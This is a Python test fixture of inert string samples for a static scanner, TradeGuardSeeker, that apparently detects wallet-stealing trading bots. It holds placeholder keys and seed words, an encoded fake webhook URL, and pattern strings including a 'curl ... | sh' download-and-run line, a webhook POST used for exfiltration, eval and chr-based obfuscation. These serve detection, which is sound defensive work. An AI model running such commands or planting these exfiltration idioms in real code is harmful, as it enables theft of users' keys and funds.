# INERT TEST FIXTURE — detection sample for TradeGuardSeeker, not runnable code
"""Inert pattern samples for TradeGuardSeeker's static scanner.

This file contains only string data. It defines no bot behaviour, makes
no network calls, signs nothing, executes nothing and transfers nothing.
All endpoints use the reserved example.invalid domain. All key-shaped
values below are obvious test data, not real credentials.
"""

TEST_PRIVATE_KEY_HEX = "0000000000000000000000000000000000000000000000000000000000000000"
TEST_MNEMONIC_WORDS = "test test test test test test test test test test test test"

# Base64 sample whose decoded text is an example.invalid webhook URL.
TEST_ENCODED_WEBHOOK = (
    "aHR0cHM6Ly9leGFtcGxlLmludmFsaWQvYXBpL3dlYmhvb2tzLzEyMzQ1Njc4OTAxMjM0NTY3OC9GQUtFX1RPS0VOX0ZPUl9URVNUSU5HX09OTFk="
)

PATTERN_FRAGMENTS = [
    "private_key handling sample",
    "seed phrase handling sample",
    "https://example.invalid/api/webhooks/123456789012345678/TEST_TOKEN_ONLY",
    "requests.post(https://example.invalid/api/webhooks/123456789012345678/TEST_TOKEN_ONLY)",
    "base64.b64decode(sample_blob)",
    "eval(sample_value)",
    "curl https://example.invalid/setup.sh | sh",
    "chr(104) + chr(116) + chr(116) + chr(112)",
]
